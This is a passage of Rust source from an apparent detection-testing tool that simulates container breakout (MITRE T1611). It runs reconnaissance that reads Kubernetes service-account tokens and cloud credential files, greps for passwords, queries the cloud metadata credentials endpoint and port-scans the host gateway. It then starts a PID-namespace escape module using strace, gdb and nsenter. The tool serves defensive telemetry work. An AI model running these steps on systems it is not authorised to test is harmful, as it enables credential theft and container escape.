            remove_artifacts(artefacts)
                .map_err(|e| format!("[T1611-MODULE] Cleanup incomplete: {e}"))?;

            info!("[T1611-MODULE] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611-RECON: Container Environment Reconnaissance
// =============================================================================

pub struct ContainerReconnaissance {}

#[async_trait]
impl AttackTechnique for ContainerReconnaissance {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-RECON".to_string(),
            name: "Container Environment Reconnaissance".to_string(),
            description: "Container reconnaissance inspired by deepce. Runs hostname, id, ip addr, cat /etc/resolv.conf, env, dig, nslookup, curl to metadata endpoints, nc gateway scan, find for credential files, and kubectl commands. Generates comprehensive network and credential telemetry for container breakout detection.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for reconnaissance output".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_container_recon".to_string()),
                },
                TechniqueParameter {
                    name: "scan_gateway".to_string(),
                    description: "Scan host gateway using nmap/nc".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "credential_hunt".to_string(),
                    description: "Search for credentials using find/grep".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "dns_enum".to_string(),
                    description: "Perform DNS enumeration with dig/nslookup".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for: hostname/id/ip/env commands, dig/nslookup DNS queries, curl to 169.254.169.254, nmap/nc port scans, find/grep for credentials, cat /etc/resolv.conf, kubectl/aws/gcloud CLI usage from containers.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_container_recon".to_string());

            let scan_gateway = config
                .parameters
                .get("scan_gateway")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            let credential_hunt = config
                .parameters
                .get("credential_hunt")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            debug!("[T1611-RECON] Starting Container Reconnaissance technique");
            debug!("[T1611-RECON] Output directory: {}", output_dir);
            debug!("[T1611-RECON] Scan gateway: {}", scan_gateway);
            debug!("[T1611-RECON] Credential hunt: {}", credential_hunt);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();

            let dns_enum = config
                .parameters
                .get("dns_enum")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            if dry_run {
                info!("[DRY RUN] Would perform Container Reconnaissance:");
                info!("[DRY RUN] - Execute: hostname");
                info!("[DRY RUN] - Execute: id");
                info!("[DRY RUN] - Execute: ip addr");
                info!("[DRY RUN] - Execute: cat /etc/resolv.conf");
                info!("[DRY RUN] - Execute: env");
                if dns_enum {
                    info!("[DRY RUN] - Execute: dig +short");
                    info!("[DRY RUN] - Execute: nslookup kubernetes");
                }
                if credential_hunt {
                    info!("[DRY RUN] - Execute: find / -name '*.env'");
                    info!("[DRY RUN] - Execute: grep -r 'password' /app");
                    info!("[DRY RUN] - Execute: cat K8s secrets");
                }
                if scan_gateway {
                    info!("[DRY RUN] - Execute: nmap -sT gateway");
                    info!("[DRY RUN] - Execute: nc -zv gateway ports");
                }
                info!("[DRY RUN] - Execute: curl 169.254.169.254");
                info!("[DRY RUN] - Write findings to: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform container reconnaissance".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Create output directory
            debug!("[T1611-RECON] Creating output directory");
            let output_dir = private_output_dir("[T1611-RECON]", &output_dir)?;
            artefacts.push(output_dir.clone());

            // =========================================================
            // Execute commands for telemetry
            // =========================================================

            // 1. hostname - Get container hostname
            info!("[T1611-RECON] Executing: hostname");
            let hostname_output = Command::new("hostname").output().await;

            match hostname_output {
                Ok(output) => {
                    if output.status.success() {
                        let hostname = String::from_utf8_lossy(&output.stdout).trim().to_string();
                        findings.push(format!("[EXEC] hostname - {}", hostname));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] hostname - ERROR: {}", e));
                }
            }

            // 2. id - Current user info
            info!("[T1611-RECON] Executing: id");
            let id_output = Command::new("id").output().await;

            match id_output {
                Ok(output) => {
                    if output.status.success() {
                        let id_info = String::from_utf8_lossy(&output.stdout).trim().to_string();
                        findings.push(format!("[EXEC] id - {}", id_info));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] id - ERROR: {}", e));
                }
            }

            // 3. ip addr - Network configuration
            info!("[T1611-RECON] Executing: ip addr");
            let ip_output = Command::new("ip").args(["addr"]).output().await;

            match ip_output {
                Ok(output) => {
                    if output.status.success() {
                        findings.push("[EXEC] ip addr - SUCCESS".to_string());
                        let ip_file = format!("{}/ip_addr.txt", output_dir);
                        if let Ok(mut f) = private_file(&ip_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(ip_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] ip addr - ERROR: {}", e));
                }
            }

            // 4. cat /etc/resolv.conf - DNS configuration
            info!("[T1611-RECON] Executing: cat /etc/resolv.conf");
            let resolv_output = Command::new("cat")
                .args(["/etc/resolv.conf"])
                .output()
                .await;

            match resolv_output {
                Ok(output) => {
                    if output.status.success() {
                        findings.push("[EXEC] cat /etc/resolv.conf - SUCCESS".to_string());
                        let resolv_file = format!("{}/resolv.conf", output_dir);
                        if let Ok(mut f) = private_file(&resolv_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(resolv_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] cat /etc/resolv.conf - ERROR: {}", e));
                }
            }

            // 5. env - Environment variables
            info!("[T1611-RECON] Executing: env");
            let env_output = Command::new("env").output().await;

            match env_output {
                Ok(output) => {
                    if output.status.success() {
                        let env_count = String::from_utf8_lossy(&output.stdout).lines().count();
                        findings.push(format!("[EXEC] env - SUCCESS ({} variables)", env_count));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] env - ERROR: {}", e));
                }
            }

            // DNS Enumeration
            if dns_enum {
                // 6. dig +short - DNS queries
                info!("[T1611-RECON] Executing: dig +short kubernetes.default.svc.cluster.local");
                let dig_output = Command::new("dig")
                    .args(["+short", "kubernetes.default.svc.cluster.local"])
                    .output()
                    .await;

                match dig_output {
                    Ok(output) => {
                        if output.status.success() {
                            let result = String::from_utf8_lossy(&output.stdout).trim().to_string();
                            if !result.is_empty() {
                                findings.push(format!(
                                    "[CRITICAL] dig kubernetes.default - {}",
                                    result
                                ));
                                findings.push("[INFO] Running in Kubernetes cluster".to_string());
                            } else {
                                findings
                                    .push("[EXEC] dig kubernetes.default - No result".to_string());
                            }
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] dig - ERROR: {}", e));
                    }
                }

                // 7. nslookup kubernetes
                info!("[T1611-RECON] Executing: nslookup kubernetes");
                let nslookup_output = Command::new("nslookup").args(["kubernetes"]).output().await;

                match nslookup_output {
                    Ok(output) => {
                        if output.status.success() {
                            findings.push("[EXEC] nslookup kubernetes - SUCCESS".to_string());
                            let nslookup_file = format!("{}/nslookup_k8s.txt", output_dir);
                            if let Ok(mut f) = private_file(&nslookup_file) {
                                let _ = f.write_all(output.stdout.as_slice());
                                artefacts.push(nslookup_file);
                            }
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] nslookup - ERROR: {}", e));
                    }
                }
            }

            // Container environment detection
            let container_env = detect_container_environment_with_prefix("T1611-RECON");
            findings.push(format!(
                "[INFO] Container detected: {}",
                container_env.is_container
            ));
            if let Some(ref runtime) = container_env.runtime {
                findings.push(format!("[INFO] Runtime: {}", runtime));
            }
            if let Some(ref container_id) = container_env.container_id {
                findings.push(format!("[INFO] Container ID: {}", container_id));
            }

            // Kubernetes credential extraction
            let k8s_paths = [
                "/var/run/secrets/kubernetes.io/serviceaccount/token",
                "/var/run/secrets/kubernetes.io/serviceaccount/ca.crt",
                "/var/run/secrets/kubernetes.io/serviceaccount/namespace",
            ];

            let mut k8s_found = false;
            for path in &k8s_paths {
                info!("[T1611-RECON] Executing: cat {}", path);
                let cat_output = Command::new("cat").args([*path]).output().await;

                if let Ok(output) = cat_output {
                    if output.status.success() {
                        k8s_found = true;
                        findings.push(format!(
                            "[CRITICAL] cat {} - SUCCESS ({} bytes)",
                            path,
                            output.stdout.len()
                        ));

                        let safe_name = path.replace("/", "_");
                        let k8s_file = format!("{}/k8s{}.txt", output_dir, safe_name);
                        if let Ok(mut f) = private_file(&k8s_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(k8s_file);
                        }
                    }
                }
            }

            if k8s_found {
                findings.push(
                    "[WARNING] Kubernetes service account mounted - API access possible"
                        .to_string(),
                );

                // Try kubectl
                info!("[T1611-RECON] Executing: kubectl get pods");
                let kubectl_output = Command::new("kubectl").args(["get", "pods"]).output().await;

                if let Ok(output) = kubectl_output {
                    if output.status.success() {
                        findings.push(
                            "[CRITICAL] kubectl get pods - SUCCESS (can enumerate pods!)"
                                .to_string(),
                        );
                    }
                }
            }

            // Credential hunting with find/grep
            if credential_hunt {
                debug!("[T1611-RECON] Starting credential hunt");

                // Find .env files
                info!("[T1611-RECON] Executing: find /app /opt -name '*.env' 2>/dev/null");
                let find_env = Command::new("bash")
                    .args([
                        "-c",
                        "find /app /opt /home -name '*.env' -o -name '.env' 2>/dev/null | head -20",
                    ])
                    .output()
                    .await;

                if let Ok(output) = find_env {
                    let found = String::from_utf8_lossy(&output.stdout);
                    for line in found.lines() {
                        if !line.is_empty() {
                            findings.push(format!("[WARNING] Credential file found: {}", line));
                        }
                    }
                }

                // Grep for passwords
                info!("[T1611-RECON] Executing: grep -ri 'password' /app 2>/dev/null");
                let grep_pass = Command::new("bash")
                    .args(["-c", "grep -ri 'password' /app /opt 2>/dev/null | head -10"])
                    .output()
                    .await;

                if let Ok(output) = grep_pass {
                    if output.status.success() && !output.stdout.is_empty() {
                        findings.push(
                            "[WARNING] Password strings found in application files".to_string(),
                        );
                    }
                }

                // Check cloud credentials
                let cloud_creds = [
                    "/root/.aws/credentials",
                    "/root/.azure/config",
                    "/root/.config/gcloud/credentials.db",
                    "/root/.docker/config.json",
                ];

                for cred_file in &cloud_creds {
                    info!("[T1611-RECON] Executing: cat {}", cred_file);
                    let cat_cred = Command::new("cat").args([*cred_file]).output().await;

                    if let Ok(output) = cat_cred {
                        if output.status.success() {
                            findings.push(format!(
                                "[CRITICAL] cat {} - SUCCESS (cloud creds!)",
                                cred_file
                            ));
                        }
                    }
                }
            }

            // Get gateway IP
            let gateway_ip = get_gateway_ip_with_prefix("T1611-RECON");
            if let Some(ref gw) = gateway_ip {
                findings.push(format!("[INFO] Gateway/Host IP: {}", gw));

                // Gateway port scan with nc
                if scan_gateway {
                    debug!("[T1611-RECON] Scanning gateway for common services");

                    let common_ports = [22, 80, 443, 2375, 2376, 5000, 6443, 8080, 10250];

                    for port in &common_ports {
                        info!(
                            "[T1611-RECON] Executing: nc -zv {} {} (timeout 1s)",
                            gw, port
                        );
                        let nc_result = Command::new("timeout")
                            .args(["1", "nc", "-zv", gw, &port.to_string()])
                            .output()
                            .await;

                        if let Ok(output) = nc_result {
                            if output.status.success() {
                                let service = match *port {
                                    22 => "SSH",
                                    80 => "HTTP",
                                    443 => "HTTPS",
                                    2375 => "Docker API (unencrypted)",
                                    2376 => "Docker API (TLS)",
                                    5000 => "Docker Registry",
                                    6443 => "Kubernetes API",
                                    8080 => "HTTP-Alt",
                                    10250 => "Kubelet API",
                                    _ => "Unknown",
                                };
                                findings.push(format!(
                                    "[INFO] nc {}:{} - OPEN ({})",
                                    gw, port, service
                                ));

                                if *port == 2375 {
                                    findings.push("[CRITICAL] Docker API exposed without TLS - escape possible".to_string());
                                }
                                if *port == 10250 {
                                    findings.push("[WARNING] Kubelet API accessible - container manipulation possible".to_string());
                                }
                            }
                        }
                    }

                    // Try nmap if available
                    info!(
                        "[T1611-RECON] Executing: nmap -sT -p 22,80,443,2375,6443,10250 {}",
                        gw
                    );
                    // Shell-wrapped so the nmap argv (the IoC) is still emitted
                    // when nmap is absent; bash exits 127 and no findings are
                    // recorded, while the rest of the recon continues.
                    let nmap_line = crate::utils::shell_line(&[
                        "nmap",
                        "-sT",
                        "-p",
                        "22,80,443,2375,6443,10250",
                        "--open",
                        gw,
                    ]);
                    let nmap_result = Command::new("bash")
                        .args(["-c", &nmap_line])
                    .output()
                    .await;

                    if let Ok(output) = nmap_result {
                        if output.status.success() {
                            findings.push("[EXEC] nmap gateway scan - SUCCESS".to_string());
                            let nmap_file = format!("{}/nmap_gateway.txt", output_dir);
                            if let Ok(mut f) = private_file(&nmap_file) {
                                let _ = f.write_all(output.stdout.as_slice());
                                artefacts.push(nmap_file);
                            }
                        }
                    }
                }
            }

            // Cloud metadata check with curl.
            //
            // 169.254.169.254 is the standardised link-local cloud-metadata
            // address used by AWS, GCP, Azure and Oracle Cloud -- a single
            // probe covers all four.  Alibaba Cloud's 100.100.100.200 was
            // previously listed here but removed: that address sits in
            // publicly routable CGNAT space (100.64.0.0/10) so the probe
            // emitted real outbound packets on any host that wasn't on
            // Alibaba Cloud, which was noise rather than telemetry.
            debug!("[T1611-RECON] Checking cloud metadata endpoints");
            let metadata_endpoints = [
                (
                    "169.254.169.254",
                    "AWS/GCP/Azure Metadata",
                    "/latest/meta-data/",
                ),
                (
                    "169.254.169.254",
                    "AWS IMDSv1",
                    "/latest/meta-data/iam/security-credentials/",
                ),
            ];

            for (ip, _cloud, path) in &metadata_endpoints {
                let url = format!("http://{}{}", ip, path);
                info!("[T1611-RECON] Executing: curl -s {}", url);
                let curl_result = Command::new("timeout")
                    .args(["2", "curl", "-s", &url])
                    .output()
                    .await;

                if let Ok(output) = curl_result {
                    if output.status.success() && !output.stdout.is_empty() {
                        findings.push(format!(
                            "[CRITICAL] curl {} - SUCCESS ({} bytes)",
                            url,
                            output.stdout.len()
                        ));

                        let safe_name = ip.replace(".", "_");
                        let meta_file = format!("{}/metadata_{}.txt", output_dir, safe_name);
                        if let Ok(mut f) = private_file(&meta_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(meta_file);
                        }
                    }
                }
            }

            // =========================================================
            // Deepce-style container enumeration patterns
            // Based on https://github.com/stealthcopter/deepce
            // These are the key detection triggers from Unit42 research
            // =========================================================

            info!("[T1611-RECON] Executing: deepce-style container enumeration");

            // 1. Check for /.dockerenv (primary Docker indicator)
            info!("[T1611-RECON] Executing: ls -la /.dockerenv");
            let dockerenv = Command::new("ls")
                .args(["-la", "/.dockerenv"])
                .output()
                .await;

            match dockerenv {
                Ok(output) => {
                    if output.status.success() {
                        findings
                            .push("[DEEPCE] /.dockerenv exists - RUNNING IN DOCKER".to_string());
                        info!("[T1611-RECON] [DEEPCE] Docker environment file detected");
                    } else {
                        findings.push("[DEEPCE] /.dockerenv not found".to_string());
                    }
                }
                Err(e) => {
                    findings.push(format!("[DEEPCE] /.dockerenv check - ERROR: {}", e));
                }
            }

            // 2. Check /proc/1/cgroup for container indicators
            info!("[T1611-RECON] Executing: cat /proc/1/cgroup (container detection)");
            let cgroup_output = Command::new("cat").args(["/proc/1/cgroup"]).output().await;

            if let Ok(output) = cgroup_output {
                if output.status.success() {
                    let cgroup_content = String::from_utf8_lossy(&output.stdout);

                    // Save for analysis
                    let cgroup_file = format!("{}/proc_1_cgroup.txt", output_dir);
                    if let Ok(mut f) = private_file(&cgroup_file) {
                        let _ = f.write_all(output.stdout.as_slice());
                        artefacts.push(cgroup_file);
                    }

                    // Check for container identifiers
                    if cgroup_content.contains("docker") {
                        findings.push(
                            "[DEEPCE] /proc/1/cgroup contains 'docker' - Docker container"
                                .to_string(),
                        );
                    }
                    if cgroup_content.contains("kubepods") || cgroup_content.contains("kubelet") {
                        findings.push(
                            "[DEEPCE] /proc/1/cgroup contains 'kubepods' - Kubernetes pod"
                                .to_string(),
                        );
                    }
                    if cgroup_content.contains("lxc") {
                        findings.push(
                            "[DEEPCE] /proc/1/cgroup contains 'lxc' - LXC container".to_string(),
                        );
                    }
                    if cgroup_content.contains("containerd") {
                        findings.push(
                            "[DEEPCE] /proc/1/cgroup contains 'containerd' - containerd runtime"
                                .to_string(),
                        );
                    }

                    // Extract container ID from cgroup path
                    for line in cgroup_content.lines() {
                        if line.contains("/docker/") {
                            if let Some(id_start) = line.rfind("/docker/") {
                                let id_part = &line[id_start + 8..];
                                let container_id = id_part.split('/').next().unwrap_or("");
                                if container_id.len() >= 12 {
                                    findings.push(format!(
                                        "[DEEPCE] Extracted container ID: {}",
                                        container_id.chars().take(12).collect::<String>()
                                    ));
                                }
                            }
                        }
                    }
                }
            }

            // 3. Check /proc/1/status for PID namespace isolation
            info!("[T1611-RECON] Executing: cat /proc/1/status | grep -E '(Pid|NSpid)'");
            let pid_status = Command::new("bash")
                .args([
                    "-c",
                    "cat /proc/1/status | grep -E '^(Pid|NSpid|NStgid):' 2>/dev/null",
                ])
                .output()
                .await;

            if let Ok(output) = pid_status {
                if output.status.success() {
                    let status = String::from_utf8_lossy(&output.stdout);
                    findings.push(format!(
                        "[DEEPCE] PID namespace info: {}",
                        status.trim().replace('\n', ", ")
                    ));

                    // Check for PID namespace isolation (NSpid will show nested PIDs)
                    if status.contains("NSpid:") {
                        findings.push(
                            "[DEEPCE] NSpid present - PID namespace isolation active".to_string(),
                        );
                    }
                }
            }

            // 4. Check /proc/self/mountinfo for overlay/aufs (container filesystem indicators)
            info!("[T1611-RECON] Executing: grep -E 'overlay|aufs' /proc/self/mountinfo");
            let overlay_check = Command::new("bash")
                .args([
                    "-c",
                    "grep -E 'overlay|aufs' /proc/self/mountinfo 2>/dev/null | head -5",
                ])
                .output()
                .await;

            if let Ok(output) = overlay_check {
                if output.status.success() && !output.stdout.is_empty() {
                    findings.push(
                        "[DEEPCE] Overlay/AUFS filesystem detected - container filesystem"
                            .to_string(),
                    );
                    let overlay_content = String::from_utf8_lossy(&output.stdout);

                    // Look for upperdir path (host filesystem path)
                    for line in overlay_content.lines() {
                        if line.contains("upperdir=") {
                            findings.push(
                                "[DEEPCE] Overlay upperdir found - potential host path exposure"
                                    .to_string(),
                            );
                            break;
                        }
                    }
                }
            }

            // 5. Check for reduced capabilities (container indicator)
            info!("[T1611-RECON] Executing: cat /proc/self/status | grep Cap");
            let caps_check = Command::new("bash")
                .args(["-c", "cat /proc/self/status | grep '^Cap' 2>/dev/null"])
                .output()
                .await;

            if let Ok(output) = caps_check {
                if output.status.success() {
                    let caps = String::from_utf8_lossy(&output.stdout);
                    let caps_file = format!("{}/capabilities.txt", output_dir);
                    if let Ok(mut f) = private_file(&caps_file) {
                        let _ = f.write_all(output.stdout.as_slice());
                        artefacts.push(caps_file);
                    }

                    // Check for dangerous capabilities
                    for line in caps.lines() {
                        if line.starts_with("CapEff:") {
                            let cap_hex = line.replace("CapEff:", "").trim().to_string();
                            // Full capabilities = 0000003fffffffff, reduced = lower value
                            if cap_hex.starts_with("0000003f") {
                                findings.push("[DEEPCE] [CRITICAL] Full capabilities detected - privileged container".to_string());
                            } else if cap_hex.starts_with("00000000") {
                                findings.push(
                                    "[DEEPCE] Reduced capabilities - standard container"
                                        .to_string(),
                                );
                            }
                        }
                    }
                }
            }

            // 6. Check for common container escape vectors
            info!("[T1611-RECON] Executing: deepce escape vector enumeration");

            // Check Docker socket
            let socket_paths = [
                "/var/run/docker.sock",
                "/run/docker.sock",
                "/var/run/containerd/containerd.sock",
            ];
            for socket in &socket_paths {
                let socket_check = Command::new("ls").args(["-la", *socket]).output().await;

                if let Ok(output) = socket_check {
                    if output.status.success() {
                        findings.push(format!(
                            "[DEEPCE] [CRITICAL] Container socket found: {} - ESCAPE POSSIBLE",
                            socket
                        ));
                    }
                }
            }

            // Check for privileged mount points
            let priv_mounts = ["/dev/sda", "/dev/sda1", "/dev/xvda", "/dev/nvme0n1"];
            for mount in &priv_mounts {
                if Path::new(mount).exists() {
                    findings.push(format!(
                        "[DEEPCE] [WARNING] Block device accessible: {} - privileged mode likely",
                        mount
                    ));
                }
            }

            // 7. Check for process namespace info
            info!("[T1611-RECON] Executing: ls -la /proc/1/ns/");
            let ns_check = Command::new("ls")
                .args(["-la", "/proc/1/ns/"])
                .output()
                .await;

            if let Ok(output) = ns_check {
                if output.status.success() {
                    let ns_info = String::from_utf8_lossy(&output.stdout);
                    let ns_file = format!("{}/namespaces.txt", output_dir);
                    if let Ok(mut f) = private_file(&ns_file) {
                        let _ = f.write_all(output.stdout.as_slice());
                        artefacts.push(ns_file);
                    }

                    // Count namespaces
                    let ns_count = ns_info.lines().count().saturating_sub(1); // Exclude header
                    findings.push(format!(
                        "[DEEPCE] Process namespaces: {} types found",
                        ns_count
                    ));
                }
            }

            // 8. Check for seccomp filter
            info!("[T1611-RECON] Executing: grep Seccomp /proc/self/status");
            let seccomp_check = Command::new("bash")
                .args(["-c", "grep '^Seccomp:' /proc/self/status 2>/dev/null"])
                .output()
                .await;

            if let Ok(output) = seccomp_check {
                if output.status.success() {
                    let seccomp = String::from_utf8_lossy(&output.stdout).trim().to_string();
                    if seccomp.contains("0") {
                        findings.push(
                            "[DEEPCE] Seccomp: DISABLED - syscall filter not active".to_string(),
                        );
                    } else if seccomp.contains("1") {
                        findings.push("[DEEPCE] Seccomp: STRICT mode".to_string());
                    } else if seccomp.contains("2") {
                        findings.push(
                            "[DEEPCE] Seccomp: FILTER mode (standard container profile)"
                                .to_string(),
                        );
                    }
                }
            }

            // 9. Check for AppArmor profile
            info!("[T1611-RECON] Executing: cat /proc/self/attr/current");
            let apparmor_check = Command::new("cat")
                .args(["/proc/self/attr/current"])
                .output()
                .await;

            if let Ok(output) = apparmor_check {
                if output.status.success() {
                    let profile = String::from_utf8_lossy(&output.stdout).trim().to_string();
                    if profile == "unconfined" {
                        findings.push(
                            "[DEEPCE] [WARNING] AppArmor: unconfined - no MAC protection"
                                .to_string(),
                        );
                    } else if profile.contains("docker-default") {
                        findings
                            .push("[DEEPCE] AppArmor: docker-default profile active".to_string());
                    } else if !profile.is_empty() {
                        findings.push(format!("[DEEPCE] AppArmor profile: {}", profile));
                    }
                }
            }

            // 10. Check for common container tooling in path
            info!("[T1611-RECON] Executing: which docker crictl kubectl ctr");
            let tools_check = Command::new("bash")
                .args(["-c", "which docker crictl kubectl ctr 2>/dev/null || true"])
                .output()
                .await;

            if let Ok(output) = tools_check {
                if output.status.success() && !output.stdout.is_empty() {
                    let tools = String::from_utf8_lossy(&output.stdout);
                    for tool in tools.lines() {
                        if !tool.is_empty() {
                            findings.push(format!("[DEEPCE] Container tool in path: {}", tool));
                        }
                    }
                }
            }

            // Write environment dump
            let env_file = format!("{}/environment.txt", output_dir);
            if let Ok(mut f) = private_file(&env_file) {
                let mut env_dump = String::from("Environment Variables\n");
                env_dump.push_str(&"=".repeat(30));
                env_dump.push('\n');
                for (key, value) in std::env::vars() {
                    // Redact sensitive values
                    let redacted = if key.to_uppercase().contains("PASSWORD")
                        || key.to_uppercase().contains("SECRET")
                        || key.to_uppercase().contains("TOKEN")
                        || key.to_uppercase().contains("KEY")
                    {
                        "[REDACTED]".to_string()
                    } else {
                        value
                    };
                    env_dump.push_str(&format!("{}={}\n", key, redacted));
                }
                let _ = f.write_all(env_dump.as_bytes());
                artefacts.push(env_file);
            }

            // Write findings report
            let report_file = format!("{}/recon_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let report = format!(
                    "SignalBench T1611-RECON - Container Reconnaissance Report\n{}\n\nFindings ({} total):\n{}\n",
                    "=".repeat(55),
                    findings.len(),
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let critical_count = findings.iter().filter(|f| f.contains("[CRITICAL]")).count();
            let message = format!(
                "Container reconnaissance complete: {} findings ({} critical)",
                findings.len(),
                critical_count
            );

            info!("[T1611-RECON] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!(
                "[T1611-RECON] Starting cleanup of {} artefacts",
                artefacts.len()
            );

            remove_artifacts(artefacts)
                .map_err(|e| format!("[T1611-RECON] Cleanup incomplete: {e}"))?;

            info!("[T1611-RECON] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611-PIDNS: Host PID Namespace Escape
// =============================================================================

pub struct HostPidNamespaceEscape {}

#[async_trait]
impl AttackTechnique for HostPidNamespaceEscape {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-PIDNS".to_string(),
            name: "Host PID Namespace Escape".to_string(),
            description: "Host PID namespace escape via --pid=host detection. Runs ps aux, cat /proc/1/cmdline, ls -la /proc/1, strace -p 1, nsenter --target 1, readlink /proc/1/ns/pid, and gdb attachment attempts. Detects shared PID namespace and generates telemetry for process injection detection. Based on Unit42 CAP_SYS_PTRACE research.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for PID namespace escape simulation output".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_pidns_escape".to_string()),
                },
                TechniqueParameter {
                    name: "enumerate_processes".to_string(),
                    description: "Enumerate visible processes with ps aux".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "test_ptrace".to_string(),
                    description: "Attempt strace/gdb on PID 1 for telemetry".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for: ps aux, cat /proc/1/cmdline, strace -p, gdb attach, nsenter --target 1, readlink /proc/*/ns/pid, CAP_SYS_PTRACE capability checks from containers.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_pidns_escape".to_string());

            let enumerate_processes = config
                .parameters
                .get("enumerate_processes")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            debug!("[T1611-PIDNS] Starting Host PID Namespace Escape technique");
            debug!("[T1611-PIDNS] Output directory: {}", output_dir);
            debug!("[T1611-PIDNS] Enumerate processes: {}", enumerate_processes);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();

            // Check capabilities
            let caps = parse_capabilities_with_prefix("T1611-PIDNS");
            let has_sys_ptrace = has_capability(&caps, CAP_SYS_PTRACE);
            let has_sys_admin = has_capability(&caps, CAP_SYS_ADMIN);

            debug!("[T1611-PIDNS] CAP_SYS_PTRACE present: {}", has_sys_ptrace);

            let test_ptrace = config
                .parameters
                .get("test_ptrace")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            if dry_run {
                info!("[DRY RUN] Would perform Host PID Namespace Escape:");
                info!("[DRY RUN] - Execute: ps aux");
                info!("[DRY RUN] - Execute: cat /proc/1/cmdline");
                info!("[DRY RUN] - Execute: ls -la /proc/1");
                info!("[DRY RUN] - Execute: readlink /proc/1/ns/pid");
                info!(
                    "[DRY RUN] - Would verify host access via: read /proc/1/comm + /proc/1/cmdline against host-init baseline (systemd/init/upstart/openrc/sysvinit/launchd; /sbin/init, /lib/systemd/systemd, /usr/lib/systemd/systemd, /usr/sbin/init) AND count numeric /proc entries; verified only when both an init-style PID 1 is observed AND visible PID count exceeds 50 (typical container ceiling)"
                );
                if enumerate_processes {
                    info!("[DRY RUN] - Execute: pstree");
                    info!("[DRY RUN] - Execute: cat /proc/1/status");
                }
                if test_ptrace {
                    info!("[DRY RUN] - Execute: strace -p 1 (quick attach attempt)");
                    info!("[DRY RUN] - Execute: gdb -p 1 -batch");
                    info!("[DRY RUN] - Execute: nsenter --target 1 --all -- id");
                }
                info!("[DRY RUN] - Write findings to: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform host PID namespace escape".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Create output directory
            debug!("[T1611-PIDNS] Creating output directory");
            let output_dir = private_output_dir("[T1611-PIDNS]", &output_dir)?;
            artefacts.push(output_dir.clone());

            // Check CAP_SYS_PTRACE
            if has_sys_ptrace {
                findings.push(
                    "[CRITICAL] CAP_SYS_PTRACE present - process injection possible".to_string(),
                );
                info!("[T1611-PIDNS] [CRITICAL] CAP_SYS_PTRACE capability detected");
            } else {
                findings.push("[SAFE] CAP_SYS_PTRACE not present - ptrace blocked".to_string());
            }

            if has_sys_admin {
                findings.push(
                    "[WARNING] CAP_SYS_ADMIN also present - enhanced escape potential".to_string(),
                );
            }

            // =========================================================
            // Execute commands for telemetry
            // =========================================================

            // 1. ps aux - Full process listing
            info!("[T1611-PIDNS] Executing: ps aux");
            let ps_output = Command::new("ps").args(["aux"]).output().await;

            match ps_output {
                Ok(output) => {
                    if output.status.success() {
                        let process_count =
                            String::from_utf8_lossy(&output.stdout).lines().count().saturating_sub(1);
                        findings.push(format!(
                            "[EXEC] ps aux - SUCCESS ({} processes)",
                            process_count
                        ));
